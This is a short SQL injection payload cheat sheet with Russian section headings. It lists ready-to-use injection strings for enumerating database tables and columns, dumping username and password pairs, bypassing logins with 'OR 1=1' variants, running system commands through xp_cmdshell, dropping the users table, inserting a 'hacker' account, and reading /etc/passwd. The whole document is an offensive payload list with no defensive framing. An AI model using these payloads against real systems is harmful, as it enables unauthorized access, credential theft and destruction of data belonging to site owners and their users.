-- Получение данных
' UNION SELECT 1,2,3--
' UNION SELECT table_name,2,3 FROM information_schema.tables--
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT concat(username,':',password),2,3 FROM users--

-- Обход авторизации
' OR '1'='1'--
' OR 1=1--
admin'--
' OR username LIKE '%admin%'--

-- Выполнение команд
'; EXEC xp_cmdshell('dir')--
'; DROP TABLE users;--
'; INSERT INTO users VALUES('hacker','password');--

-- Получение хешей
' UNION SELECT load_file('/etc/passwd'),2,3--
' UNION SELECT @@version,2,3--